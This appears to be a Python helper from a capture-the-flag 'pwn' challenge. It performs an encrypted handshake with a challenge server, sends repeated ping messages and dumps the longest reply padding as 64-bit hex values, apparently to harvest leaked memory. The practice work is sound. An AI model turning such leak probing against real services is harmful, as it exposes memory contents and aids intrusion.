import sys, struct
sys.path.insert(0, "C:/dev/repos/ctf/pwn/random_bytes/handout")
from tgdc_client import Session, SockIO, C, i32, i64, Closed
import select
class WSock(SockIO):
    def recv(self):
        r,_,_ = select.select([self.s],[],[],0.5)
        if not r: return b""
        d = self.s.recv(65536)
        if not d: raise Closed("closed")
        return d
host, port = sys.argv[1], int(sys.argv[2])
s = Session(WSock(host, port), "C:/dev/repos/ctf/pwn/random_bytes/handout/dc_public.pem").handshake()
best = b""
for k in range(int(sys.argv[3]) if len(sys.argv) > 3 else 20):
    s.send_encrypted(i32(C["ping"]) + i64(k))
    a = s.recv_encrypted()
    if len(a["padding"]) > len(best): best = a["padding"]
print(len(best))
for o in range(0, len(best) - 7, 8):
    v = struct.unpack_from("<Q", best, o)[0]
    print(hex(o), hex(v))
